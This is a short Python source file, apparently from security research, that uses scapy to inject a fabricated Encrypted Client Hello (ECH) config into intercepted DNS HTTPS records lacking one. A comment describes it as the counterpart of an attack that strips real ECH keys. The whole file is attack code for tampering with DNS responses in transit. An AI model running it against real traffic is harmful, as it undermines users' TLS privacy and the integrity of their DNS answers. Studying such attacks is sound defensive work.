#ECH Fake-Config Injection Function:

#Import Libraries:
from scapy.all import SvcParam
from helper_functs.fakeECHConfig import echConfigFakeGen #makes the fake ech bytes

def injectECHkey(httpsRecord,targetDomain): #mirrors ECHstrimIMAttack but inserts a fake ech key instead of stripping the real one
    svcParams=httpsRecord.svc_params #extract SVC Parameters (alpn,no-default-alpn,port,ipv4hint,ech, ...)
    svcParamsLen=len(svcParams)
    
    newSvcParams=[] #will be used to store the new parameters

    isEchPresent=False #keeps track if the record already carries a real ech key
    for i in range(svcParamsLen):
        svcParam=svcParams[i] #extract each SVC parameter
        newSvcParams.append(svcParam) #copy everything over untouched

        if (svcParam.key==5): #5 is the ech key
            isEchPresent=True

    #only inject if there is no ech already, if the real one is there we leave the record alone
    if (isEchPresent==False):
        fakeEch=echConfigFakeGen(targetDomain) #publicName pinned to targetDomain so a fallback still serves the right site
        ECHsvcParam=SvcParam(key=5,value=fakeEch) #wrap the fake bytes as a svc param

        newSvcParamsLen=len(newSvcParams)
        echInsertPos=newSvcParamsLen #default is the end, if nothing has a bigger key
        #svc params have to stay in ascending key order, so find the first one bigger than 5
        for i in range(newSvcParamsLen):
            if (newSvcParams[i].key>5):
                echInsertPos=i
                break
        newSvcParams.insert(echInsertPos,ECHsvcParam)

        httpsRecord.svc_params=newSvcParams
        del httpsRecord.rdlen #delete the old length so scapy recalculates it when the packet is rebuilt

    #returns True only if a fake key was actually injected
    if (isEchPresent==True):
        isInjectECH=False
    else:
        isInjectECH=True

    return isInjectECH